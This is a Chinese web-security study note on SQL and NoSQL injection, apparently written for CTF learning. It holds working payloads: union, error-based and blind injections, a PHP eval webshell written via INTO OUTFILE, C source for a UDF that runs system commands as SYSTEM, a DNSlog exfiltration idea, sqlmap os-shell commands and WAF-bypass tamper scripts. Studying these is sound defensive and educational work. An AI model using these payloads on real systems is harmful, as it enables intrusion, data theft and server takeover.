---
title: "Weber 的自我修养 Ⅴ：SQL 注入篇"
date: 2026-11-18T20:00:00+08:00
lastmod: 2026-11-18T20:00:00+08:00
draft: false
description: "SQL 注入篇：注入点判断、union/报错/布尔/时间盲注、CRUD 场景的报错注入、堆叠与二次注入，以及 sqlmap 常用命令与 tamper 清单"
tags: ["Web安全", "SQL注入"]
categories: ["技术笔记"]
---

# 前言

一个Web狗的自我修养

> [!TIP]
>
> 学了这么久了,也有一年了,浑浑噩噩的,抽课余时间学.还是很菜.又到了找班上的年纪.在此发现对于web的学习或者说对于整个安全方向的学习,我着相了,为什么这么说呢.我总是想着从基础一步一步堆上去,但殊不知基础这个东西太广泛我觉得应该是遇到一个去学一个,在学某个点的途中一定有你还不知道的其他点就tm跟goto一样再点进去看接着学.看多了就记住了.

# SQL注入

sql注入现在越来越少了而且很多厂商逐渐开始不收录sql注入了但是其实论CTF中还是有出现只不过基本都是跟开发语言那些挂钩了例如ORM。这个分为sql和nosql两种。纯sql注入真不要去想了，我认为比较重要的两个点一个是报错，一个是无回显的盲注判断。需要考虑注入点入不入库，还有就是看防护策略是WAF还是预编译，预编译就建议不看了。如果是黑盒可以使用更换Content-Type这个header来赌运气看能否绕过要么就是打框架漏洞了。

## 怀疑点

SQL注入一般出现在我们说的是这个数据和后端数据库有交互，像一般的查询口，搜索框这些，其实一般进行增删改查也就是CRUD操作的时候也是有可能的。这里举几个例子说一下以Mysql为例

```sql
SELECT * FROM users WHERE id = '1' AND name = '$name' ;
```

比如查询语句这样子写，可控值是id。最常我们用的payload就是联合查询也就是使用union写这个id的值先 order by 出有几列然后比如说有3列

```sql
1 union select 1,database(),3#
```

然后就是跟着找库名表名字段名。就不多演示了。 有回显的情况下还可以报错注入和布尔注入，报错注入的话前提条件是应用会把报错信息（`$con->error` 或 `mysqli_error($con)`）打印出来。常用的报错函数除了floor那个还有`extractvalue(1,concat(0x7e,(database())))`和`updatexml(1,concat(0x7e,(database())),1)`，MySQL 5.1.5 往上都支持，比floor rand那个稳。另外有回显的登录口还有万能密码`' or 1=1#`这种经典中的经典。真碰上无回显无报错还有个带外的思路：Windows 下的 MySQL 可以用 UNC 路径把数据带出去（`\\dnslog地址\xx`），配合 DNSlog 平台收请求；Linux 上 MySQL 没有原生的带外手段，就只能老老实实布尔和时间盲注。布尔注入的话也是基于要回显的情况然后比如说我们报表名，有一个表是叫flag然后你可以写条件判断语句看这个表是不是叫flag。令我印象比较深刻的是某次XCTF联赛关于PG数据库的布尔盲注，就是一个一个猜写条件语句看他字母的ascii是哪一个最后拼接这种一般可以写布尔盲注的脚本来解决。相信各位师傅也有而且让ai写也行，某包都能写吧。比如`if(database()='flag','ok','no')`

## CRUD

先说一个点首先我们知道常规的联合查询注入其实都是sql语句`SELECT`啥啥啥的凭借造成的而如果是增删改查的语句呢就不会有联合查询这一说法比如UPDATE或者INSERT,CREATE之类的操作。就是说CRUD我们肯定不能再`UNION SELECT`巴拉巴拉之类的

你比如说这么写这个sql语句

```php
$id=$_GET['id'];
$users=$_GET['user'];
$pass=$_GET['passwd'];
$sql="insert into users (id,name,password) values ('$id','$users','$pass');";
```

就可以这样`' or (select 1 from(select count(*),concat( floor(rand(0)*2),0x7e,(database()),0x7e)x from information_schema.character_sets group by x)a) or '`同理我们可以总结一下

```sql
#INSERT
or (select 1 from(select count(*),concat( floor(rand(0)*2),0x7e,(database()),0x7e)x from information_schema.character_sets group by x)a) or '
#UPDATE
' or (select 1 from(select count(*),concat( floor(rand(0)*2),0x7e,(database()),0x7e)x from information_schema.character_sets group by x)a) or '' where id=2;
#DELETE
1 or (select 1 from(select count(*),concat( floor(rand(0)*2),0x7e,(database()),0x7e)x from information_schema.character_sets group by x)a);

```

然后单独说两个小点就是**堆叠注入**和**二次注入**，堆叠注入就是一条语句执行完之后打;然后接着写另一条语句两条都会执行，在php中主要是使用`mysqli_multi_query()`导致的如果使用`mysqli_query()`就只执行一个。至于**二次注入**我们直接通过两段代码来看

```php
//提交参数
<?php
$conn = mysqli_connect("localhost","root","root","test");
$user = $_POST['username'];
$pass = $_POST['password'];
// 转义
$user_escape = addslashes($user);
$sql = "INSERT INTO user(username,password) VALUES ('$user_escape','$pass')";
mysqli_query($conn,$sql);
echo "注册成功";
?>
```

```php
//使用
<?php
$conn = mysqli_connect("localhost","root","root","test");
$uid = $_POST['id'];
// 从数据库取出之前存好的 username = admin'#
$res = mysqli_query($conn,"select username from user where id=$uid");
$row = mysqli_fetch_assoc($res);
$uname = $row['username'];

// 直接拼接
$newpass = $_POST['newpass'];
$sql = "UPDATE user SET password='$newpass' WHERE username='$uname'";
mysqli_query($conn,$sql);
echo "密码修改完成";
?>
```

我们把两段是sql语句单独提出来看

```sql
INSERT INTO user(username,password) VALUES ('$user_escape','$pass')#注册功能
UPDATE user SET password='$newpass' WHERE username='$uname'#修改功能
```

注册的时候我们如果传入user=admin '#然后经过转义入库然后在改密码的时候进行拼接实际语句就变成了`UPDATE user SET password='$newpass' WHERE username='admin'#'`是不是就修改了admin的密码。或者我们传入的是`1' or 1=1#`那么就拼接为了`UPDATE user SET password='$newpass' WHERE username='1' or 1=1#'`是不是全真表达所有密码都跟着被改掉了。

顺带补一句addslashes，这种转义在GBK编码的库下还能被宽字节吃掉：传一个`%df'`，转义出来的`%5c`会跟`%df`凑成一个合法的GBK汉字，引号就逃逸出来了，也就是常说的宽字节注入，sqlmap里unmagicquotes那个tamper就是这个原理。utf8的库没这个问题。

## 时间盲注

之前提到的都是有回显有报错的场景，有的时候可能不会有回显和报错那么这个时候就需要用到sleep()函数来判断到底存不存在注入点，这个思路常用在各种blind的注入中去判断。其实之前我们也提到了报错注入和布尔盲注那么这里给大家补充一些常用的函数

```sql
like 'ro%'            #判断ro或ro...是否成立 
regexp '^flag[a-z]' #匹配flag及flag...等
if(条件,5,0)          #条件成立 返回5 反之 返回0 这个比较重要
sleep(5)              #SQL语句延时执行5秒
mid(a,b,c)            #从位置b开始，截取a字符串的c位
substr(a,b,c)         #从位置b开始，截取字符串a的c长度
left(a,b)           #left(database(),1) 取库名左侧第一位
length(database())=8  #判断数据库database()名的长度
ord(x)=97           #ord 与 ascii 等价，判断 x 的 ascii 是否为 97

```

以一个示例的payload来看

```sql
?id=1' and if(ascii(substr(database(),1,1))=115,sleep(3),1)--+
```

如果数据库名的第一个字符的ascii码值是115那么就延迟3秒。

```sql
?id=1' and if(1=1,BENCHMARK(5000000,md5('test')),1)--+
```

sleep被过滤时可以用benchmark。这里只是为了制造时间延迟看不懂没啥关系。

## 权限与文件读写

等下sqlmap那一节会看到`--is-dba`、`--privileges`、`--file-read`这些参数，这里先说清楚为什么要知道数据库用户是谁。注入点到手第一步除了拖数据就是看当前用户，`user()`和`current_user()`一把就能看到，前者是你连接时填的用户，后者是实际鉴权用的账号，有时候两个是不一样的。是root或者带FILE权限那玩法直接翻倍，普通业务账号就只能老老实实拖数据。

```sql
user()               #连接时填的用户名
current_user()       #实际鉴权用的账号
@@datadir            #数据目录的绝对路径
@@secure_file_priv   #文件读写的限制情况
```

`@@secure_file_priv`这个值值得单独说：NULL是禁止读写文件，空着是不限制，给个路径就只能在那个目录里玩。MySQL 5.7往后默认给你锁到`/var/lib/mysql-files/`，所以文件读写这个点在新版本上基本凉一半。

条件满足了的话两个用法：

```sql
select load_file('/etc/passwd');                                        #读文件
select '<?php @eval($_POST[1]);?>' into outfile '/var/www/html/1.php';  #写shell
```

`load_file()`读文件，`into outfile`写shell，还有个`dumpfile`它写进去不会自动补换行，写二进制或者单行内容用它。这几个的前提都是FILE权限加`@@secure_file_priv`放行，缺一个就是想peach。

## UDF提权

上面写文件那个动作，很多时候最终目的就是挂UDF。UDF全称User Defined Function，MySQL支持加载一个动态库（Windows是.dll，Linux是.so），把库里导出的函数注册成SQL函数，注册完之后就能在SQL里直接调用它执行系统命令。所以整个利用的思考过程是这样的：我要在服务器上执行命令，MySQL本身没有执行命令的函数，但是它允许我加载任意一个动态库来扩展函数，那我写一个会调用系统命令的动态库给它加载不就完了。

先看前置条件：

```sql
select version();      --确认版本和平台
select user();         --root或者带FILE权限才有得玩
select @@plugin_dir;   --动态库必须放在这个目录里，5.1以上才强制
```

MySQL 5.1以前.dll扔到系统PATH目录（比如C://Windows//System32）就行，5.1开始强制要求放在`@@plugin_dir`下，这个目录默认是`安装目录\lib\plugin`，不存在的话得先想办法把目录建出来（比如配合webshell mkdir），MySQL自己是不会帮你创建目录的。Windows下MySQL服务基本都是SYSTEM身份在跑的，所以UDF出来的命令执行就是SYSTEM，这也是它比一般webshell提权更香的原因。

动态库的源码，核心就是注册一个`sys_eval`函数，把传进来的字符串丢给`_popen`执行再把结果带回来：

```c
#include <windows.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <mysql.h>

my_bool sys_eval_init(UDF_INIT *initid, UDF_ARGS *args, char *message) {
    initid->max_length = 65535;
    return 0;
}

char *sys_eval(UDF_INIT *initid, UDF_ARGS *args, char *result,
               unsigned long *length, char *is_null, char *error) {
    char buf[16384];
    size_t len;
    FILE *pipe;

    if (args->arg_count < 1 || args->args[0] == NULL) {
        *is_null = 1;
        return NULL;
    }

    pipe = _popen(args->args[0], "r");
    if (pipe == NULL) {
        *is_null = 1;
        return NULL;
    }

    len = fread(buf, 1, sizeof(buf) - 1, pipe);
    buf[len] = '\0';
    _pclose(pipe);

    char *out = malloc(len + 1);
    memcpy(out, buf, len + 1);
    *length = len;
    *is_null = 0;
    return out;
}
```

编译：Linux下`gcc -g -shared -fPIC -o udf.so udf.c`，Windows下用MinGW的`gcc -shared -o udf.dll udf.c -I"mysql头文件目录"`。不过一般不用自己编，sqlmap自带现成的`data/udf/mysql/windows/64/lib_mysqludf_sys.dll_`（后缀多了个下划线是被它的cloak工具混淆过的，拿`extra/cloak/cloak.py -d`解开就是能用的dll），里面除了sys_eval还有sys_exec、sys_get、sys_set这些。

注册流程常规就是五步：

```sql
-- 1.把动态库写进 plugin 目录（dumpfile 写二进制不会补换行，hex 形式绕开文本限制）
select 0x4d5a900003000000... into dumpfile 'D:////mysql////lib////plugin////udf.dll';

-- 2.注册函数
create function sys_eval returns string soname 'udf.dll';

-- 3.执行命令
select sys_eval('whoami');

-- 4.删痕迹
drop function sys_eval;
```

第3步执行出来如果是SYSTEM，那就是这台机的最终权限了。其实你用sqlmap的`--os-shell`去打MySQL，它背后自动做的就是这一套：把cloak里的动态库解密、写进plugin目录、注册sys_exec然后给你一个交互式命令行，所以手工走一遍的意义就是明白sqlmap帮你干了啥，以及自动化工具打不动的时候你还能手动来。

有几个坑提一嘴：一是MySQL 8对plugin目录的校验更严了而且UDF本身也在被逐步弃用，5.x上玩得最多；二是`secure_file_priv`不放行的话写文件那步就直接死掉；三是plugin目录不存在时写文件会失败，得先靠别的洞把目录建出来。

## sqlmap的使用

由于sql注入现在真的很少而且价值已经不大了所以我们学会使用sqlmap就行了至于其他数据库的现在只需要把思路了解了剩下的交给ai大人就行了。

```bash
python sqlmap.py -u "url" //最常见的直接尝试如果url里面有get请求的参数他会尝试直接注入。
//如果上一步成了就可以接着爆库名
python sqlmap.py -u "url" --current-db 
//接着就是爆表名
python sqlmap.py -u "url" --tables -D "要查的库名"
//爆字段
python sqlmap.py -u "url" --columns -T "要查的表名" -D "目标的库名"
//查值
python sqlmap.py -u "url" --dump -C "要查的字段" -T "目标的表名" -D "目标的库名"
//直接查所有的数据库
python sqlmap.py -u "url" --dbs
//查看是不是高权限
python sqlmap.py -u "url" --is-dba --privileges
//读取文件（看权限）
python sqlmap.py -u "url" --file-read "path"
//写文件（看权限）
python sqlmap.py -u "url" --file-write "当前目录的要写的文件" --file-dest "目标路径"
//命令执行（看权限）
python sqlmap.py -u "url" --os-cmd="要执行的指令"
//拿shell（看权限）
python sqlmap.py -u "url" --os-shell 
//直接丢数据包给他看（推荐方式）在要注入的地方加*告诉它否则默认全测
python sqlmap.py -r 1.txt
//挂代理
python sqlmap.py -r 1.txt --proxy "http://127.0.0.1:7879"
```

常用指令就是这些当然其实大多数时候还是使用-r参数直接读请求包。然后就是使用tamper进行绕过。本身sqlmap有自带的一些tamper具体使用就直接

```bash
python sqlmap.py -r 1.txt --tamper=<脚本名字>
```
| 支持的数据库 | 编号 | 脚本名称 | 作用 | 实现方式 |
| ---- | ---- | ---- | ---- | ---- |
| all | 1 | apostrophemask.py | 用utf8代替引号 | ("1 AND '1'='1") '1 AND %EF%BC%871%EF%BC%87=%EF%BC%871' |
| all | 2 | base64encode.py | 用base64编码替换 | ("1' AND SLEEP(5)#") 'MScgQU5EIFNMRUVQKDUpIw==' |
| all | 3 | multiplespaces.py | 围绕SQL关键字添加多个空格 | ('1 UNION SELECT foobar') '1    UNION     SELECT   foobar' |
| all | 4 | space2plus.py | 用+替换空格 | ('SELECT id FROM users') 'SELECT+id+FROM+users' |
| all | 5 | nonrecursivereplacement.py | 双重查询语句。取代predefined SQL关键字with表示 suitable for替代（例如 .replace("SELECT","") filters | ('1 UNION SELECT 2--') '1 UNIOUNIONN SELESELECTCT 2--' |
| all | 6 | space2randomblank.py | 代替空格字符（" "）从一个随机的空白字符可选字符的有效集 | ('SELECT id FROM users') 'SELECT%0Did%0DFROM%0Ausers' |
| all | 7 | unionalltounion.py | 替换UNION ALL SELECT 为 UNION SELECT | ('-1 UNION ALL SELECT') '-1 UNION SELECT' |
| all | 8 | securesphere.py | 追加特制的字符串 | ('1 AND 1=1') "1 AND 1=1 and '0having'='0having'" |
| mssql | 1 | space2hash.py | 绕过过滤‘=’ 替换空格字符（"），（' – '）后跟一个破折号注释，一个随机字符串和一个新行（' n'） | '1 AND 9227=9227'  '1--nVNaVoPYeva%0AAND--ngNvzqu%0A9227=9227' |
| mssql | 2 | equaltolike.py | like 代替等号 | Input: SELECT * FROM users WHERE id=1<br>Output: SELECT * FROM users WHERE id LIKE 1 |
| mssql | 3 | space2mssqlblank.py(mssql) | 空格替换为其它空符号 | Input: SELECT id FROM users<br>Output: SELECT%08id%02FROM%0Fusers |
| mssql | 4 | space2mssqlhash.py | 替换空格 | ('1 AND 9227=9227') '1%23%0AAND%23%0A9227=9227' |
| mssql | 5 | between.py | 用between替换大于号（>） | ('1 AND A > B--') '1 AND A NOT BETWEEN 0 AND B--' |
| mssql | 6 | percentage.py | asp允许每个字符前面添加一个%号 | Input: SELECT FIELD FROM TABLE<br>Output: %S%E%L%E%C%T %F%I%E%L%D %F%R%O%M %T%A%B%L%E |
| mssql | 7 | sp_password.py | 追加sp_password'从DBMS日志的自动模糊处理的有效载荷的末尾 | ('1 AND 9227=9227-- ') '1 AND 9227=9227-- sp_password' |
| mssql | 8 | charencode.py | url编码 | Input: SELECT FIELD FROM%20TABLE<br>Output: %53%45%4c%45%43%54%20%46%49%45%4c%44%20%46%52%4f%4d%20%54%41%42%4c%45 |
| mssql | 9 | randomcase.py | 随机大小写 | Input: INSERT<br>Output: InsERt |
| mssql | 10 | charunicodeencode.py | 字符串 unicode 编码 | Input: SELECT FIELD%20FROM TABLE<br>Output: %u0053%u0045%u004c%u0045%u0043%u0054%u0020%u0046%u0049%u0045%u004c%u0044%u0020%u0046%u0052%u004f%u004d%u0020%u0054%u0041%u0042%u004c%u0045 |
| mssql | 11 | space2comment.py | Replaces space character (' ') with comments '/**/' | Input: SELECT id FROM users<br>Output: SELECT//id//FROM/**/users |
| mysql >= 5.1.13 | 1 | equaltolike.py | like 代替等号 | Input: SELECT * FROM users WHERE id=1<br>Output: SELECT * FROM users WHERE id LIKE 1 |
| mysql >= 5.1.13 | 2 | greatest.py | 绕过过滤'>' ,用GREATEST替换大于号。 | ('1 AND A > B') '1 AND GREATEST(A,B+1)=A' |
| mysql >= 5.1.13 | 3 | apostrophenullencode.py | 绕过过滤双引号，替换字符和双引号。 | tamper("1 AND '1'='1") '1 AND %00%271%00%27=%00%271' |
| mysql >= 5.1.13 | 4 | ifnull2ifisnull.py | 绕过对 IFNULL 过滤。 替换类似'IFNULL(A, B)'为'IF(ISNULL(A), B, A)' | ('IFNULL(1, 2)') 'IF(ISNULL(1),2,1)' |
| mysql >= 5.1.13 | 5 | space2mssqlhash.py | 替换空格 | ('1 AND 9227=9227') '1%23%0AAND%23%0A9227=9227' |
| mysql >= 5.1.13 | 6 | modsecurityversioned.py | 过滤空格，包含完整的查询版本注释 | ('1 AND 2>1--') '1 /*!30874AND 2>1*/--' |
| mysql >= 5.1.13 | 7 | space2mysqlblank.py | 空格替换其它空白符号(mysql) | Input: SELECT id FROM users<br>Output: SELECT%0Bid%0BFROM%A0users |
| mysql >= 5.1.13 | 8 | between.py | 用between替换大于号（>） | ('1 AND A > B--') '1 AND A NOT BETWEEN 0 AND B--' |
| mysql >= 5.1.13 | 9 | modsecurityzeroversioned.py | 包含了完整的查询与零版本注释 | ('1 AND 2>1--') '1 /*!00000AND 2>1*/--' |
| mysql >= 5.1.13 | 10 | space2mysqldash.py | 替换空格字符（"）（' – '）后跟一个破折号注释一个新行（' n'） | ('1 AND 9227=9227') '1--%0AAND--%0A9227=9227' |
| mysql >= 5.1.13 | 11 | bluecoat.py | 代替空格字符后与一个有效的随机空白字符的SQL语句。 然后替换=为like | ('SELECT id FROM users where id = 1') 'SELECT%09id FROM users where id LIKE 1' |
| mysql >= 5.1.13 | 12 | percentage.py | asp允许每个字符前面添加一个%号 | Input: SELECT FIELD FROM TABLE<br>Output: %S%E%L%E%C%T %F%I%E%L%D %F%R%O%M %T%A%B%L%E |
| mysql >= 5.1.13 | 13 | charencode.py | url编码 | Input: SELECT FIELD FROM%20TABLE<br>Output: %53%45%4c%45%43%54%20%46%49%45%4c%44%20%46%52%4f%4d%20%54%41%42%4c%45 |
| mysql >= 5.1.13 | 14 | randomcase.py | 随机大小写 | Input: INSERT<br>Output: InsERt |
| mysql >= 5.1.13 | 15 | versionedkeywords.py | Encloses each non-function keyword with versioned MySQL comment | Input: 1 UNION ALL SELECT NULL, NULL, CONCAT(CHAR(58,104,116,116,58),IFNULL(CAST(CURRENT_USER() AS CHAR),CHAR(32)),CHAR(58,100,114,117,58))#<br>Output: 1/*!UNION**!ALL**!SELECT**!NULL*/,/*!NULL*/, CONCAT(CHAR(58,104,116,116,58),IFNULL(CAST(CURRENT_USER()/*!AS**!CHAR*/),CHAR(32)),CHAR(58,100,114,117,58))# |
| mysql >= 5.1.13 | 16 | space2comment.py | Replaces space character (' ') with comments '/**/' | Input: SELECT id FROM users<br>Output: SELECT//id//FROM/**/users |
| mysql >= 5.1.13 | 17 | charunicodeencode.py | 字符串 unicode 编码 | Input: SELECT FIELD%20FROM TABLE<br>Output: %u0053%u0045%u004c%u0045%u0043%u0054%u0020%u0046%u0049%u0045%u004c%u0044%u0020%u0046%u0052%u004f%u004d%u0020%u0054%u0041%u0042%u004c%u0045 |
| mysql >= 5.1.13 | 18 | versionedmorekeywords.py | 注释绕过 | Input: 1 UNION ALL SELECT NULL, NULL, CONCAT(CHAR(58,122,114,115,58),IFNULL(CAST(CURRENT_USER() AS CHAR),CHAR(32)),CHAR(58,115,114,121,58))#<br>Output: 1/*!UNION**!ALL**!SELECT**!NULL*/,/*!NULL*/,/*!CONCAT*/(/*!CHAR*/(58,122,114,115,58),/*!IFNULL*/(CAST(/*!CURRENT_USER*/()/*!AS**!CHAR*/),/*!CHAR*/(32)),/*!CHAR*/(58,115,114,121,58))# |
| MySQL < 5.1 | 19 | halfversionedmorekeywords.py | 关键字前加注释 | Input: value' UNION ALL SELECT CONCAT(CHAR(58,107,112,113,58),IFNULL(CAST(CURRENT_USER() AS CHAR),CHAR(32)),CHAR(58,97,110,121,58)), NULL, NULL# AND ‘QDWa’='QDWa<br>Output: value'/*!0UNION/*!0ALL/*!0SELECT/*!0CONCAT(/*!0CHAR(58,107,112,113,58),/*!0IFNULL(CAST(/*!0CURRENT_USER()/*!0AS/*!0CHAR),/*!0CHAR(32)),/*!0CHAR(58,97,110,121,58)), NULL, NULL#/*!0AND ‘QDWa’='QDWa |
| MySQL < 5.1 | 20 | halfversionedmorekeywords.py | 当数据库为mysql时绕过防火墙，每个关键字之前添加 mysql版本评论 | Input: value' UNION ALL SELECT CONCAT(CHAR(58,107,112,113,58),IFNULL(CAST(CURRENT_USER() AS CHAR),CHAR(32)),CHAR(58,97,110,121,58)), NULL, NULL# AND 'QDWa'='QDWa<br>Output: value'/*!0UNION/*!0ALL/*!0SELECT/*!0CONCAT(/*!0CHAR(58,107,112,113,58),/*!0IFNULL(CAST(/*!0CURRENT_USER()/*!0AS/*!0CHAR),/*!0CHAR(32)),/*!0CHAR(58,97,110,121,58)),/*!0NULL,/*!0NULL#/*!0AND 'QDWa'='QDWa |
| MySQL >= 5.1.13 | 21 | space2morehash.py | 空格替换为 #号 以及更多随机字符串 换行符 | Input: 1 AND 9227=9227<br>Output: 1%23PTTmJopxdWJ%0AAND%23cWfcVRPV%0A9227=9227 |
| Oracle | 1 | greatest.py | 绕过过滤’>’ ,用GREATEST替换大于号。 | ('1 AND A > B') '1 AND GREATEST(A,B+1)=A' |
| Oracle | 2 | apostrophenullencode.py | 绕过过滤双引号，替换字符和双引号。 | tamper("1 AND '1'='1") '1 AND %00%271%00%27=%00%271' |
| Oracle | 3 | between.py | 用between替换大于号（>） | ('1 AND A > B--') '1 AND A NOT BETWEEN 0 AND B--' |
| Oracle | 4 | charencode.py | url编码 | Input: SELECT FIELD FROM%20TABLE<br>Output: %53%45%4c%45%43%54%20%46%49%45%4c%44%20%46%52%4f%4d%20%54%41%42%4c%45 |
| Oracle | 5 | randomcase.py | 随机大小写 | Input: INSERT<br>Output: InsERt |
| Oracle | 6 | charunicodeencode.py | 字符串 unicode 编码 | Input: SELECT FIELD%20FROM TABLE<br>Output: %u0053%u0045%u004c%u0045%u0043%u0054%u0020%u0046%u0049%u0045%u004c%u0044%u0020%u0046%u0052%u004f%u004d%u0020%u0054%u0041%u0042%u004c%u0045 |
| Oracle | 7 | space2comment.py | Replaces space character (‘ ‘) with comments ‘/**/’ | Input: SELECT id FROM users<br>Output: SELECT//id//FROM/**/users |
| PostgreSQL | 1 | greatest.py | 绕过过滤’>’ ,用GREATEST替换大于号。 | ('1 AND A > B') '1 AND GREATEST(A,B+1)=A' |
| PostgreSQL | 2 | apostrophenullencode.py | 绕过过滤双引号，替换字符和双引号。 | tamper("1 AND '1'='1") '1 AND %00%271%00%27=%00%271' |
| PostgreSQL | 3 | between.py | 用between替换大于号（>） | ('1 AND A > B--') '1 AND A NOT BETWEEN 0 AND B--' |
| PostgreSQL | 4 | percentage.py | asp允许每个字符前面添加一个%号 | Input: SELECT FIELD FROM TABLE<br>Output: %S%E%L%E%C%T %F%I%E%L%D %F%R%O%M %T%A%B%L%E |
| PostgreSQL | 5 | charencode.py | url编码 | Input: SELECT FIELD FROM%20TABLE<br>Output: %53%45%4c%45%43%54%20%46%49%45%4c%44%20%46%52%4f%4d%20%54%41%42%4c%45 |
| PostgreSQL | 6 | randomcase.py | 随机大小写 | Input: INSERT<br>Output: InsERt |
| PostgreSQL | 7 | charunicodeencode.py | 字符串 unicode 编码 | Input: SELECT FIELD%20FROM TABLE<br>Output: %u0053%u0045%u004c%u0045%u0043%u0054%u0020%u0046%u0049%u0045%u004c%u0044%u0020%u0046%u0052%u004f%u004d%u0020%u0054%u0041%u0042%u004c%u0045 |
| PostgreSQL | 8 | space2comment.py | Replaces space character (‘ ‘) with comments ‘/**/’ | Input: SELECT id FROM users<br>Output: SELECT//id//FROM/**/users |
| Access | 1 | appendnullbyte.py | 在有效负荷结束位置加载零字节字符编码 | ('1 AND 1=1') '1 AND 1=1%00' |
| 其他 | - | chardoubleencode.py | 双url编码(不处理以编码的) | Input: SELECT FIELD FROM%20TABLE<br>Output: %2553%2545%254c%2545%2543%2554%2520%2546%2549%2545%254c%2544%2520%2546%2552%254f%254d%2520%2554%2541%2542%254c%2545 |
| 其他 | - | unmagicquotes.py | 宽字符绕过 GPC addslashes | Input: 1′ AND 1=1<br>Output: 1%bf%27 AND 1=1– |
| 其他 | - | randomcomments.py | 用/**/分割sql关键字 | ‘INSERT’ becomes ‘IN//S//ERT’ |

分享一下我常用的，我下了新的这个sqlmap，它更细了，比如有这个space2mysqlblank这种具体到数据库的替换。

```text
base64encode --b64编码
nonrecursivereplacement   --双写绕过
space2randomblank ---空格绕过    
between  ---替换>
equaltolike   ---like换=
charencode    ---url编码
randomcase   ---随机大小写
versionedmorekeywords  ---内联注释
halfversionedmorekeywords  ---内联注释
```

然后就是这个tamper是可以自己写的而我们让ai写也行但是前提是我们需要知道怎么去绕过，是大小写呢还是双写呢，为啥这样可以绕过呢之类的会写的自己看那个脚本格式改就行了他就是把 payload 做了加工

## NoSQL注入

开头说了分sql和nosql两种，这里把nosql这半边补上，以MongoDB为例。它没有union和报错那一套，打法变成了操作符绕过：登录处后端如果这样写`db.users.find({user: username, pass: password})`而参数直接来自JSON请求体，那就可以传`{"user": {"$ne": ""}, "pass": {"$ne": ""}}`，意思是不等于空，直接返回第一条用户数据完成登录。还有`$gt`、`$regex`配合逐字符猜密码。PHP 老版本还能用数组传参`user[$ne]=&pass[$ne]=`达到同样效果。本质是把“数据”传成了“操作符”，跟 sql 注入把“数据”拼成“语句”是一个道理。判断的话看接口吃不吃 JSON body、报错里有没有 Mongo 的字段名，NoSQLMap 这类工具可以辅助。
